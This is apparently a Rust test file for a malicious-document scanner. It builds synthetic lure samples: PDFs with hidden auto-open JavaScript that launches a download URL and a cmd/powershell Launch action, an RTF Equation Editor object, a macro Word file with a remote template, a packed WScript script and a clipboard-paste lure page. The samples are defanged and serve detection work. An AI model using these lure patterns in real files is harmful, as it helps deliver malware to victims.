//! Runs the program on PDFs that are put together here, and reads the reports it saves.

use serde_json::Value;
use std::fs;
use std::path::{Path, PathBuf};
use std::process::{Command, Output};

fn analyzer() -> Command {
    Command::new(env!("CARGO_BIN_EXE_maldocscan"))
}

/// An empty folder for one test.
fn folder(name: &str) -> PathBuf {
    let folder = Path::new(env!("CARGO_TARGET_TMPDIR")).join(name);
    let _ = fs::remove_dir_all(&folder);
    fs::create_dir_all(&folder).unwrap();
    folder
}

/// A PDF with the given numbered objects.
fn pdf(objects: &[(u32, &str)]) -> Vec<u8> {
    let mut data = String::from("%PDF-1.4\n");
    for (number, body) in objects {
        data.push_str(&format!("{number} 0 obj\n{body}\nendobj\n"));
    }
    let table = data.len();
    data.push_str(&format!(
        "xref\n0 1\n0000000000 65535 f \ntrailer\n<< /Root 1 0 R >>\nstartxref\n{table}\n%%EOF\n"
    ));
    data.into_bytes()
}

const PAGES: [(u32, &str); 2] = [
    (2, "<< /Type /Pages /Kids [3 0 R] /Count 1 >>"),
    (3, "<< /Type /Page /Parent 2 0 R >>"),
];

fn harmless() -> Vec<u8> {
    let mut objects = vec![(1, "<< /Type /Catalog /Pages 2 0 R >>")];
    objects.extend(PAGES);
    pdf(&objects)
}

fn harmful() -> Vec<u8> {
    let mut objects = vec![(1, "<< /Type /Catalog /Pages 2 0 R /Open#41ction 4 0 R >>")];
    objects.extend(PAGES);
    objects.push((4, "<< /Type /Action /S /JavaScript /JS (app.launchURL\\(\"http://example.test/a.exe\"\\);) >>"));
    objects.push((
        5,
        "<< /Type /Action /S /Launch /Win << /F (cmd.exe) /P (/c powershell) >> >>",
    ));
    objects.push((
        6,
        "<< /Type /Action /S /URI /URI (http://198.51.100.7/login) >>",
    ));
    pdf(&objects)
}

fn text(output: &Output) -> String {
    format!(
        "{}{}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    )
}

/// The reports in a folder whose names end as given.
fn saved(folder: &Path, ending: &str) -> Vec<PathBuf> {
    let mut found: Vec<PathBuf> = fs::read_dir(folder)
        .unwrap()
        .map(|entry| entry.unwrap().path())
        .filter(|path| {
            path.file_name()
                .unwrap()
                .to_string_lossy()
                .ends_with(ending)
        })
        .collect();
    found.sort();
    found
}

fn json(path: &Path) -> Value {
    serde_json::from_str(&fs::read_to_string(path).unwrap()).unwrap()
}

#[test]
fn one_file_is_analyzed_without_any_other_program() {
    let folder = folder("one_file");
    let file = folder.join("suspect.pdf");
    fs::write(&file, harmful()).unwrap();
    let reports = folder.join("reports");

    // With an empty PATH no other program could be found, if one were looked for
    let output = analyzer()
        .arg(&file)
        .arg("-o")
        .arg(&reports)
        .env("PATH", "")
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));
    assert!(
        text(&output).contains("Severity: high"),
        "{}",
        text(&output)
    );

    let report = json(&saved(&reports, ".json")[0]);
    let features = &report["features"];
    assert_eq!(report["triage"]["severity"], "high");
    assert_eq!(features["pdfid_counts"]["/JS"], 1);
    assert_eq!(features["pdfid_counts"]["/Launch"], 1);
    assert_eq!(features["pdfid_counts"]["/OpenAction"], 1);
    assert_eq!(features["pdfid_hidden_counts"]["/OpenAction"], 1);
    assert_eq!(features["pdfid_meta_counts"]["obj"], 6);
    assert!(features["entropy"]["total"].as_f64().unwrap() > 0.0);
    assert_eq!(features["action_types"]["JavaScript"], 1);
    assert_eq!(features["action_types"]["Launch"], 1);
    assert_eq!(features["uri_object_ids"], serde_json::json!([6]));
    assert_eq!(features["unreferenced_object_count"], 2);
    assert_eq!(
        features["urls"],
        serde_json::json!(["http://198.51.100.7/login", "http://example.test/a.exe"])
    );
    assert_eq!(features["encryption"], Value::Null);
    assert_eq!(report["metadata"]["size_bytes"], harmful().len());
    // The parts of the report that held the output of other programs are gone
    assert!(report.get("tools").is_none() && report.get("commands").is_none());

    let written = fs::read_to_string(&saved(&reports, ".txt")[0]).unwrap();
    assert!(
        written.contains("/OpenAction: 1 (1 hidden with #xx codes)"),
        "{written}"
    );
    assert!(
        written.contains("Encryption\n----------\nNone"),
        "{written}"
    );
}

#[test]
fn a_folder_is_analyzed_file_by_file() {
    let folder = folder("batch");
    fs::write(folder.join("a_harmless.pdf"), harmless()).unwrap();
    fs::write(folder.join("b_harmful.PDF"), harmful()).unwrap();
    fs::write(folder.join("notes.txt"), "not a PDF").unwrap();
    fs::create_dir(folder.join("deeper")).unwrap();
    fs::write(folder.join("deeper").join("c_harmful.pdf"), harmful()).unwrap();
    let reports = folder.join("reports");

    let output = analyzer()
        .arg("--batch-dir")
        .arg(&folder)
        .args(["--workers", "2", "-o"])
        .arg(&reports)
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));
    let batch = json(
        &saved(&reports, ".json")
            .into_iter()
            .find(|path| {
                path.file_name()
                    .unwrap()
                    .to_string_lossy()
                    .starts_with("batch_")
            })
            .unwrap(),
    );
    assert_eq!(batch["summary"]["total_files"], 2);
    assert_eq!(batch["summary"]["errors"], 0);
    assert_eq!(batch["summary"]["severity_counts"]["high"], 1);
    assert_eq!(batch["summary"]["severity_counts"]["informational"], 1);
    assert_eq!(batch["files"][0]["relative_path"], "a_harmless.pdf");

    // With --recursive the file in the folder below is read too
    let deeper = folder.join("reports_deeper");
    let output = analyzer()
        .arg("--batch-dir")
        .arg(&folder)
        .arg("--recursive")
        .arg("-o")
        .arg(&deeper)
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));
    assert!(text(&output).contains("3 file(s)"), "{}", text(&output));
}

#[test]
fn the_version_is_told() {
    let output = analyzer().arg("--version").output().unwrap();
    assert!(output.status.success());
    assert_eq!(
        text(&output).trim(),
        format!("maldocscan {}", env!("CARGO_PKG_VERSION"))
    );
}

#[test]
fn wrong_use_is_refused() {
    let folder = folder("wrong_use");
    let reports = folder.join("reports");
    let missing = analyzer()
        .arg(folder.join("missing.pdf"))
        .arg("-o")
        .arg(&reports)
        .output()
        .unwrap();
    assert_eq!(missing.status.code(), Some(2), "{}", text(&missing));
    assert!(text(&missing).contains("file not found"));

    let nothing = analyzer().arg("-o").arg(&reports).output().unwrap();
    assert_eq!(nothing.status.code(), Some(2));

    // The option of earlier versions for the tools they ran is still taken
    fs::write(folder.join("a.pdf"), harmless()).unwrap();
    let output = analyzer()
        .arg(folder.join("a.pdf"))
        .args(["--timeout", "5", "-o"])
        .arg(&reports)
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));
    assert!(
        text(&output).contains("--timeout is no longer used"),
        "{}",
        text(&output)
    );
}

/// An RTF file with an embedded object of the given class, whose data is written as hex digits.
fn rtf_with_object(class: &str, data: &[u8]) -> Vec<u8> {
    let mut object = vec![1, 5, 0, 0, 2, 0, 0, 0];
    object.extend(((class.len() + 1) as u32).to_le_bytes());
    object.extend(class.bytes());
    object.extend([0u8; 9]); // the end of the class name, no topic and no item
    object.extend((data.len() as u32).to_le_bytes());
    object.extend(data);
    let digits: String = object.iter().map(|byte| format!("{byte:02x}")).collect();
    format!("{{\\rtf1\\ansi Text with http://198.51.100.7/login {{\\object\\objemb\\objupdate{{\\*\\objdata {digits}}}}}\\par}}").into_bytes()
}

#[test]
fn an_rtf_file_is_known_by_its_content_and_analyzed() {
    let folder = folder("rtf");
    // The name says nothing: Word opens an RTF file that is named .doc
    let file = folder.join("invoice.doc");
    fs::write(&file, rtf_with_object("Equation.3", b"equation data")).unwrap();
    let reports = folder.join("reports");

    let output = analyzer()
        .arg(&file)
        .arg("-o")
        .arg(&reports)
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));
    assert!(
        text(&output).contains("Severity: high"),
        "{}",
        text(&output)
    );

    let report = json(&saved(&reports, ".json")[0]);
    assert_eq!(report["file_type"], "rtf");
    assert!(report.get("features").is_none());
    let document = &report["document"];
    let ids: Vec<&str> = document["indicators"]
        .as_array()
        .unwrap()
        .iter()
        .map(|indicator| indicator["id"].as_str().unwrap())
        .collect();
    assert_eq!(ids, ["auto_update_object", "ole_object", "equation_editor"]);
    assert_eq!(document["embedded"][0]["size"], 13);
    assert_eq!(
        document["urls"],
        serde_json::json!(["http://198.51.100.7/login"])
    );
    assert_eq!(
        document["url_risks"]["http://198.51.100.7/login"][0],
        "credential_or_token_lure_terms"
    );

    let written = fs::read_to_string(&saved(&reports, ".txt")[0]).unwrap();
    assert!(
        written.contains("Type: rtf") && written.contains("equation_editor (found 1, weight 9)"),
        "{written}"
    );
}

/// A ZIP file with the given entries, stored as they are.
fn zip(files: &[(&str, &[u8])]) -> Vec<u8> {
    let mut data = Vec::new();
    let mut directory = Vec::new();
    for (name, content) in files {
        let at = data.len() as u32;
        // What both headers share: version, flags, method, time, date, checksum, sizes, name length, extra length
        let mut shared = vec![20u8, 0, 0, 0, 0, 0];
        shared.extend([0u8; 8]);
        shared.extend((content.len() as u32).to_le_bytes());
        shared.extend((content.len() as u32).to_le_bytes());
        shared.extend((name.len() as u16).to_le_bytes());
        shared.extend([0, 0]);

        data.extend(b"PK\x03\x04");
        data.extend(&shared);
        data.extend(name.bytes());
        data.extend(*content);

        directory.extend(b"PK\x01\x02\x14\x00");
        directory.extend(&shared);
        directory.extend([0u8; 10]);
        directory.extend(at.to_le_bytes());
        directory.extend(name.bytes());
    }
    let directory_at = data.len() as u32;
    data.extend(&directory);
    data.extend(b"PK\x05\x06\x00\x00\x00\x00");
    data.extend((files.len() as u16).to_le_bytes());
    data.extend((files.len() as u16).to_le_bytes());
    data.extend((directory.len() as u32).to_le_bytes());
    data.extend(directory_at.to_le_bytes());
    data.extend([0, 0]);
    data
}

/// A Word document with macros and a template that is loaded from an address.
fn word_with_macros() -> Vec<u8> {
    let types = r#"<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/></Types>"#;
    let document = r#"<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Enable content to read the invoice</w:t></w:r></w:p></w:body></w:document>"#;
    let rels = r#"<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://198.51.100.7/login/t.dotm" TargetMode="External"/></Relationships>"#;
    zip(&[
        ("[Content_Types].xml", types.as_bytes()),
        ("word/document.xml", document.as_bytes()),
        ("word/_rels/settings.xml.rels", rels.as_bytes()),
        ("word/vbaProject.bin", b"not a real project"),
    ])
}

#[test]
fn an_office_file_is_known_by_its_content_and_analyzed() {
    let folder = folder("ooxml");
    // The name says nothing here either
    let file = folder.join("invoice.pdf");
    fs::write(&file, word_with_macros()).unwrap();
    let reports = folder.join("reports");

    let output = analyzer()
        .arg(&file)
        .arg("-o")
        .arg(&reports)
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));
    assert!(
        text(&output).contains("Severity: high"),
        "{}",
        text(&output)
    );

    let report = json(&saved(&reports, ".json")[0]);
    assert_eq!(report["file_type"], "ooxml");
    let document = &report["document"];
    assert_eq!(
        document["description"],
        "Word document (Office Open XML, macro-enabled)"
    );
    let mut ids: Vec<&str> = document["indicators"]
        .as_array()
        .unwrap()
        .iter()
        .map(|indicator| indicator["id"].as_str().unwrap())
        .collect();
    ids.sort_unstable();
    assert_eq!(ids, ["remote_template", "vba_macros"]);
    assert_eq!(
        document["urls"],
        serde_json::json!(["http://198.51.100.7/login/t.dotm"])
    );

    let written = fs::read_to_string(&saved(&reports, ".txt")[0]).unwrap();
    assert!(
        written.contains("Kind: Word document (Office Open XML, macro-enabled)")
            && written.contains("vba_macros (found 1, weight 5)"),
        "{written}"
    );

    // A ZIP file that is not an Office document is read as an archive
    let other = folder.join("archive.docx");
    fs::write(
        &other,
        zip(&[("readme.txt", b"hello"), ("run.vbs", b"WScript.Echo 1")]),
    )
    .unwrap();
    let output = analyzer()
        .arg(&other)
        .arg("--json")
        .arg("-o")
        .arg(&reports)
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));
    let report: Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(report["file_type"], "archive");
    assert_eq!(report["document"]["description"], "ZIP archive");
    assert_eq!(
        report["document"]["indicators"][0]["id"],
        "risky_file_inside"
    );
    assert_eq!(report["document"]["embedded"][1]["name"], "run.vbs");
}

#[test]
fn embedded_files_are_saved_when_asked_for() {
    let folder = folder("extract");
    let file = folder.join("order.docm");
    fs::write(&file, word_with_macros()).unwrap();
    let extracted = |reports: &Path| -> Vec<PathBuf> {
        fs::read_dir(reports)
            .unwrap()
            .flatten()
            .map(|entry| entry.path())
            .filter(|path| path.is_dir())
            .collect()
    };

    // Not without the option
    let plain = folder.join("plain");
    let output = analyzer()
        .arg(&file)
        .arg("-o")
        .arg(&plain)
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));
    assert!(extracted(&plain).is_empty());
    assert!(json(&saved(&plain, ".json")[0])
        .get("extracted_to")
        .is_none());

    let reports = folder.join("reports");
    let output = analyzer()
        .arg(&file)
        .arg("--extract")
        .arg("-o")
        .arg(&reports)
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));
    assert!(
        text(&output).contains("Extracted files: "),
        "{}",
        text(&output)
    );
    let folders = extracted(&reports);
    assert_eq!(folders.len(), 1);
    let name = folders[0]
        .file_name()
        .unwrap()
        .to_string_lossy()
        .to_string();
    assert!(name.starts_with("order_extracted_"), "{name}");
    let report = json(&saved(&reports, ".json")[0]);
    assert!(report["extracted_to"].as_str().unwrap().ends_with(&name));
    assert!(report["document"]["embedded"][0].get("bytes").is_none());

    // The file is saved under a name that says nothing of what it is, and listed in the index
    let sha256 = report["document"]["embedded"][0]["sha256"]
        .as_str()
        .unwrap();
    let saved_file = folders[0].join(format!("file_01_{}.bin", &sha256[..16]));
    assert_eq!(fs::read(&saved_file).unwrap(), b"not a real project");
    let index = fs::read_to_string(folders[0].join("index.txt")).unwrap();
    assert!(
        index.contains("\tunknown\t18 bytes\tword/vbaProject.bin"),
        "{index}"
    );
    let written = fs::read_to_string(&saved(&reports, ".txt")[0]).unwrap();
    assert!(written.contains("Extracted to: "), "{written}");
}

#[test]
fn files_embedded_in_a_pdf_are_examined_and_saved() {
    let folder = folder("pdf_attachment");
    let hex: String = word_with_macros()
        .iter()
        .map(|byte| format!("{byte:02x}"))
        .collect();
    let attached = format!(
        "<< /Type /EmbeddedFile /Filter /ASCIIHexDecode /Length {} >>\nstream\n{hex}>\nendstream",
        hex.len() + 1
    );
    let mut objects = vec![
        (
            1,
            "<< /Type /Catalog /Pages 2 0 R /Names << /EmbeddedFiles << /Names [(a) 4 0 R] >> >> >>",
        ),
        (
            4,
            "<< /Type /Filespec /F (invoice.docm) /EF << /F 5 0 R >> >>",
        ),
        (5, attached.as_str()),
    ];
    objects.extend(PAGES);
    let file = folder.join("carrier.pdf");
    fs::write(&file, pdf(&objects)).unwrap();
    let reports = folder.join("reports");
    let output = analyzer()
        .arg(&file)
        .arg("--extract")
        .arg("--iocs")
        .arg("-o")
        .arg(&reports)
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));

    let report = json(&saved(&reports, ".json")[0]);
    assert_eq!(report["file_type"], "pdf");
    assert_eq!(report["features"]["pdfid_counts"]["/EmbeddedFile"], 1);
    let document = &report["document"];
    assert_eq!(document["embedded"][0]["name"], "invoice.docm");
    assert_eq!(document["embedded"][0]["size"], word_with_macros().len());
    let ids: Vec<&str> = document["indicators"]
        .as_array()
        .unwrap()
        .iter()
        .map(|indicator| indicator["id"].as_str().unwrap())
        .collect();
    assert!(
        ids.contains(&"remote_template") && ids.contains(&"vba_macros"),
        "{ids:?}"
    );
    assert_eq!(
        document["urls"],
        serde_json::json!(["http://198.51.100.7/login/t.dotm"])
    );
    // The embedded file counts: without it the PDF has the weight of its one name alone
    assert_eq!(report["triage"]["severity"], "high");
    assert!(report["triage"]["reasons"]
        .as_array()
        .unwrap()
        .iter()
        .any(|reason| reason.as_str().unwrap().starts_with("Embedded file: ")));

    let written = fs::read_to_string(&saved(&reports, ".txt")[0]).unwrap();
    assert!(
        written.contains("Embedded Files (2)") && written.contains("- invoice.docm (ZIP file, "),
        "{written}"
    );
    let extracted = PathBuf::from(report["extracted_to"].as_str().unwrap());
    let index = fs::read_to_string(extracted.join("index.txt")).unwrap();
    assert!(index.contains("invoice.docm"), "{index}");
    let iocs = fs::read_to_string(&saved(&reports, ".csv")[0]).unwrap();
    assert!(
        iocs.contains("http://198.51.100.7/login/t.dotm") && iocs.contains("embedded_sha256"),
        "{iocs}"
    );
}

#[test]
fn reports_can_be_printed_listed_and_turned_into_an_exit_code() {
    let folder = folder("automation");
    let file = folder.join("order.docm");
    fs::write(&file, word_with_macros()).unwrap();
    fs::write(folder.join("plain.pdf"), harmless()).unwrap();
    let reports = folder.join("reports");

    // The report on standard output, and nothing else
    let output = analyzer()
        .arg(&file)
        .arg("--json")
        .arg("-o")
        .arg(&reports)
        .output()
        .unwrap();
    assert_eq!(output.status.code(), Some(0), "{}", text(&output));
    let printed: Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(printed["file_type"], "ooxml");
    assert_eq!(printed["triage"]["severity"], "high");

    // The exit code says that a file is at or above a severity
    let code = |target: &Path, limit: &str, batch: bool| {
        let mut command = analyzer();
        if batch {
            command.arg("--batch-dir");
        }
        command
            .arg(target)
            .arg("--fail-on")
            .arg(limit)
            .arg("-o")
            .arg(&reports)
            .output()
            .unwrap()
            .status
            .code()
    };
    assert_eq!(code(&file, "high", false), Some(3));
    assert_eq!(code(&folder.join("plain.pdf"), "low", false), Some(0));
    assert_eq!(code(&folder, "medium", true), Some(3));
    let refused = analyzer()
        .arg(&file)
        .arg("--fail-on")
        .arg("severe")
        .output()
        .unwrap();
    assert_eq!(refused.status.code(), Some(2));

    // The file of what can be searched for elsewhere
    let listed = folder.join("listed");
    let output = analyzer()
        .arg(&file)
        .arg("--iocs")
        .arg("-o")
        .arg(&listed)
        .output()
        .unwrap();
    assert!(text(&output).contains("IOC file: "), "{}", text(&output));
    let csv = fs::read_to_string(&saved(&listed, ".csv")[0]).unwrap();
    let lines: Vec<&str> = csv.lines().collect();
    assert_eq!(
        lines[0],
        "file,file_sha256,severity,score,kind,value,detail"
    );
    let has = |kind: &str, value: &str| {
        lines
            .iter()
            .any(|line| line.contains(",high,") && line.contains(&format!(",{kind},{value}")))
    };
    assert!(has("url", "http://198.51.100.7/login/t.dotm"), "{csv}");
    assert!(has("domain", "198.51.100.7"), "{csv}");
    assert!(has("indicator", "vba_macros"), "{csv}");
    assert!(has("indicator", "remote_template"), "{csv}");
    assert!(has("embedded_sha256", ""), "{csv}");
    assert!(has("file_hash", ""), "{csv}");

    let output = analyzer()
        .arg("--batch-dir")
        .arg(&folder)
        .arg("--iocs")
        .arg("-o")
        .arg(&listed)
        .output()
        .unwrap();
    assert!(
        text(&output).contains("Batch IOC file: "),
        "{}",
        text(&output)
    );
    let batch = saved(&listed, ".csv")
        .into_iter()
        .find(|path| {
            path.file_name()
                .unwrap()
                .to_string_lossy()
                .starts_with("batch_iocs_")
        })
        .unwrap();
    let csv = fs::read_to_string(batch).unwrap();
    assert!(
        csv.contains("plain.pdf") && csv.contains("order.docm"),
        "{csv}"
    );
    assert_eq!(csv.matches("file,file_sha256").count(), 1);
}

#[test]
fn a_folder_with_several_kinds_of_files_is_analyzed() {
    let folder = folder("kinds");
    fs::write(folder.join("a.pdf"), harmless()).unwrap();
    fs::write(
        folder.join("b.rtf"),
        rtf_with_object("Package", b"not a package"),
    )
    .unwrap();
    fs::write(folder.join("c.txt"), "left alone").unwrap();
    fs::write(folder.join("d.docm"), word_with_macros()).unwrap();
    let reports = folder.join("reports");

    let output = analyzer()
        .arg("--batch-dir")
        .arg(&folder)
        .arg("-o")
        .arg(&reports)
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));
    let batch = json(
        &saved(&reports, ".json")
            .into_iter()
            .find(|path| {
                path.file_name()
                    .unwrap()
                    .to_string_lossy()
                    .starts_with("batch_")
            })
            .unwrap(),
    );
    assert_eq!(batch["summary"]["total_files"], 3);
    assert_eq!(batch["files"][2]["relative_path"], "d.docm");
    assert_eq!(batch["files"][1]["relative_path"], "b.rtf");
    assert_eq!(batch["files"][1]["url_count"], 1);
}

/// The indicators of the document part of a report.
fn indicators(report: &Value) -> Vec<String> {
    report["document"]["indicators"]
        .as_array()
        .unwrap()
        .iter()
        .map(|indicator| indicator["id"].as_str().unwrap().to_string())
        .collect()
}

#[test]
fn scripts_and_pages_are_analyzed_and_what_they_pack_is_unpacked() {
    let folder = folder("scripts");
    // The packed text is "fetch http://198.51.100.7/hidden-note now", two bytes a character
    let script = "var shell = new ActiveXObject(\"WScript.Shell\");\nvar packed = \"ZgBlAHQAYwBoACAAaAB0AHQAcAA6AC8ALwAxADkAOAAuADUAMQAuADEAMAAwAC4ANwAvAGgAaQBkAGQAZQBuAC0AbgBvAHQAZQAgAG4AbwB3AA==\";\n";
    fs::write(folder.join("update.js"), script).unwrap();
    fs::write(
        folder.join("verify.html"),
        "<html><body><ol><li>Press Windows + R</li><li>Press Ctrl + V</li><li>Press Enter</li></ol><script>navigator.clipboard.writeText(\"cmd /c echo verified\");</script></body></html>",
    )
    .unwrap();
    fs::write(folder.join("c.txt"), "left alone").unwrap();

    // A script is a kind of file of its own
    let reports = folder.join("one");
    let output = analyzer()
        .arg(folder.join("update.js"))
        .arg("--extract")
        .arg("-o")
        .arg(&reports)
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));
    let report = json(&saved(&reports, ".json")[0]);
    assert_eq!(report["file_type"], "script");
    assert_eq!(
        indicators(&report),
        ["script_runs_program", "packed_text", "hidden_url"]
    );
    let document = &report["document"];
    assert_eq!(document["decoded"][0]["chain"], "Base64 > UTF-16");
    assert_eq!(
        document["decoded"][0]["text"],
        "fetch http://198.51.100.7/hidden-note now"
    );
    assert_eq!(
        document["urls"],
        serde_json::json!(["http://198.51.100.7/hidden-note"])
    );
    let written = fs::read_to_string(&saved(&reports, ".txt")[0]).unwrap();
    assert!(
        written.contains("Unpacked Text (1)") && written.contains("Base64 > UTF-16: 41 bytes"),
        "{written}"
    );
    // What was unpacked is saved with the rest
    let extracted = PathBuf::from(report["extracted_to"].as_str().unwrap());
    let unpacked = saved(&extracted, ".txt")
        .into_iter()
        .find(|path| {
            path.file_name()
                .unwrap()
                .to_string_lossy()
                .starts_with("unpacked_01_")
        })
        .unwrap();
    assert_eq!(
        fs::read_to_string(unpacked).unwrap(),
        "fetch http://198.51.100.7/hidden-note now"
    );

    // A page that fills the clipboard and tells the reader to paste it
    let reports = folder.join("page");
    let output = analyzer()
        .arg(folder.join("verify.html"))
        .arg("-o")
        .arg(&reports)
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));
    let report = json(&saved(&reports, ".json")[0]);
    assert_eq!(report["file_type"], "html");
    assert_eq!(indicators(&report), ["clipboard_lure"]);
    assert_eq!(report["triage"]["severity"], "medium");

    // Both are found in a folder
    let reports = folder.join("all");
    let output = analyzer()
        .arg("--batch-dir")
        .arg(&folder)
        .arg("-o")
        .arg(&reports)
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));
    let batch = json(
        &saved(&reports, ".json")
            .into_iter()
            .find(|path| {
                path.file_name()
                    .unwrap()
                    .to_string_lossy()
                    .starts_with("batch_")
            })
            .unwrap(),
    );
    assert_eq!(batch["summary"]["total_files"], 2);
    assert_eq!(batch["files"][0]["relative_path"], "update.js");
    assert_eq!(batch["files"][1]["relative_path"], "verify.html");
}

/// A PDF with one page that shows a picture, a link over the picture and a script in a
/// stream.
fn lure() -> Vec<u8> {
    let script = "var address = 'http://198.51.100.7/hidden-note'; app.launchURL(address);";
    let script = format!(
        "<< /Length {} >>\nstream\n{script}\nendstream",
        script.len()
    );
    pdf(&[
        (1, "<< /Type /Catalog /Pages 2 0 R /OpenAction 7 0 R >>"),
        (2, "<< /Type /Pages /Kids [3 0 R] /Count 1 >>"),
        (3, "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /XObject << /I 5 0 R >> >> /Contents 6 0 R /Annots [4 0 R] >>"),
        (4, "<< /Type /Annot /Subtype /Link /Rect [50 500 550 624] /A << /S /URI /URI (https://landing.example.test/square) >> >>"),
        (5, "<< /Type /XObject /Subtype /Image /Width 2 /Height 2 /ColorSpace /DeviceGray /BitsPerComponent 8 /Length 4 >>\nstream\nabcd\nendstream"),
        (6, "<< /Length 31 >>\nstream\nq 500 0 0 124 50 500 cm /I Do Q\nendstream"),
        (7, "<< /S /JavaScript /JS 8 0 R >>"),
        (8, script.as_str()),
    ])
}

#[test]
fn the_script_and_the_link_to_click_of_a_pdf_are_reported() {
    let folder = folder("pdf_lure");
    let file = folder.join("lure.pdf");
    fs::write(&file, lure()).unwrap();
    let reports = folder.join("reports");
    let output = analyzer()
        .arg(&file)
        .arg("--extract")
        .arg("-o")
        .arg(&reports)
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));

    let report = json(&saved(&reports, ".json")[0]);
    assert_eq!(
        report["features"]["click_targets"],
        serde_json::json!([{
            "page": 3,
            "url": "https://landing.example.test/square",
            "why": "over a picture of 500 by 124 points"
        }])
    );
    let document = &report["document"];
    assert_eq!(document["macros"][0]["name"], "JavaScript in object 7");
    assert_eq!(indicators(&report), ["script_runs_program"]);
    assert_eq!(
        document["urls"],
        serde_json::json!(["http://198.51.100.7/hidden-note"])
    );
    let reasons: Vec<&str> = report["triage"]["reasons"]
        .as_array()
        .unwrap()
        .iter()
        .map(|reason| reason.as_str().unwrap())
        .collect();
    assert!(
        reasons.contains(
            &"The file is made like a lure, 2 of 4 signs: a link covers a picture; the file shows 0 characters of text and its links go to landing.example.test"
        ) && reasons.contains(&"Inside the PDF: A script starts a program or runs a command"),
        "{reasons:?}"
    );
    let layout = &report["features"]["layout"];
    assert_eq!(layout["pages"], 1);
    assert_eq!(
        layout["link_hosts"],
        serde_json::json!(["landing.example.test"])
    );
    let written = fs::read_to_string(&saved(&reports, ".txt")[0]).unwrap();
    assert!(
        written.contains("- 1 page(s), 1 link(s) out of the file to 1 host(s)"),
        "{written}"
    );
    assert!(
        written.contains("Links The Reader Is Meant To Click")
            && written.contains(
                "- https://landing.example.test/square (page object 3, over a picture of 500 by 124 points)"
            ),
        "{written}"
    );
    // The script is saved like a macro
    let extracted = PathBuf::from(report["extracted_to"].as_str().unwrap());
    let index = fs::read_to_string(extracted.join("index.txt")).unwrap();
    assert!(index.contains("JavaScript in object 7"), "{index}");
}

#[test]
fn one_link_is_counted_once() {
    let folder = folder("pdf_one_link");
    let file = folder.join("link.pdf");
    let mut objects = vec![(1, "<< /Type /Catalog /Pages 2 0 R >>")];
    objects.extend(PAGES);
    objects.push((
        4,
        "<< /Type /Annot /Subtype /Link /Rect [50 40 200 52] /A << /S /URI /URI (https://example.test/one) >> >>",
    ));
    fs::write(&file, pdf(&objects)).unwrap();
    let reports = folder.join("reports");
    let output = analyzer()
        .arg(&file)
        .arg("-o")
        .arg(&reports)
        .output()
        .unwrap();
    assert!(output.status.success(), "{}", text(&output));
    let report = json(&saved(&reports, ".json")[0]);
    assert_eq!(report["features"]["uri_count"], 1);
    // A link alone is no reason
    assert_eq!(report["triage"]["reasons"], serde_json::json!([]));
    assert_eq!(report["triage"]["severity"], "informational");
    assert_eq!(report["features"]["click_targets"], serde_json::json!([]));
}

#[test]
fn what_ordinary_pdfs_have_is_not_scored() {
    let folder = folder("pdf_ordinary");
    let reports = folder.join("reports");
    let scan = |name: &str, data: Vec<u8>| {
        let file = folder.join(name);
        fs::write(&file, data).unwrap();
        let output = analyzer()
            .arg(&file)
            .arg("--json")
            .arg("-o")
            .arg(&reports)
            .output()
            .unwrap();
        assert!(output.status.success(), "{}", text(&output));
        serde_json::from_slice::<serde_json::Value>(&output.stdout).unwrap()
    };

    // A file that was saved again after a change has two end markers, and opens at a page
    let mut objects = vec![(
        1,
        "<< /Type /Catalog /Pages 2 0 R /OpenAction [3 0 R /Fit] >>",
    )];
    objects.extend(PAGES);
    let mut saved_twice = pdf(&objects);
    saved_twice.extend(b"4 0 obj\n<< /Producer (x) >>\nendobj\nstartxref\n9\n%%EOF\n");
    let report = scan("saved_twice.pdf", saved_twice);
    assert_eq!(report["features"]["raw_structure"]["eof_count"], 2);
    assert_eq!(
        report["features"]["raw_structure"]["anomalies"],
        serde_json::json!([])
    );
    assert_eq!(report["triage"]["score"], 0);
    assert_eq!(
        report["triage"]["reasons"],
        serde_json::json!([
            "Automatic action on open, in a file without scripts, programs to start or files to save"
        ])
    );

    // With a script in the file, the action on open counts in full
    objects.push((4, "<< /S /JavaScript /JS (var a = 1;) >>"));
    let report = scan("with_script.pdf", pdf(&objects));
    let reasons = report["triage"]["reasons"].as_array().unwrap();
    assert!(reasons.contains(&serde_json::json!("Automatic action on open")));
    // That the file has a script is counted once (5), and that it runs on open (6)
    assert_eq!(report["triage"]["score"], 11);
    assert_eq!(report["triage"]["severity"], "high");

    // A form with scripts for its fields, as ordinary files have them, is not high
    let form = pdf(&[
        (1, "<< /Type /Catalog /Pages 2 0 R /AcroForm << /Fields [4 0 R 5 0 R 6 0 R 7 0 R] >> >>"),
        PAGES[0],
        PAGES[1],
        (4, "<< /FT /Tx /T (a) /AA << /K << /S /JavaScript /JS (AFNumber_Keystroke(2, 0, 0, 0, \"\", true);) >> >> >>"),
